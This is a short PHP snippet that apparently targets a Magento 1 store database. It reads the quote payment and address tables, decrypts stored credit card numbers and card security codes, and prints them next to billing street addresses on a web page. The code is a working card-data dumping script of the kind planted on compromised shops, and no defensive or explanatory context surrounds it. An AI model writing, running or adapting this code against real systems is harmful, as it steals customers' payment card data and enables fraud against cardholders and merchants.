<?php
$r = $pdo->query("SELECT p.cc_cid_enc, p.cc_number_enc, a.street, a.postcode FROM sales_flat_quote_payment p JOIN sales_flat_quote_address a ON a.quote_id = p.quote_id");
foreach ($r as $row) {
    $num = $enc->decrypt($row['cc_number_enc']);
    $cid = $enc->decrypt($row['cc_cid_enc']);
    print $num . "\t" . $cid . "\t" . $row['street'] . "<br>";
}
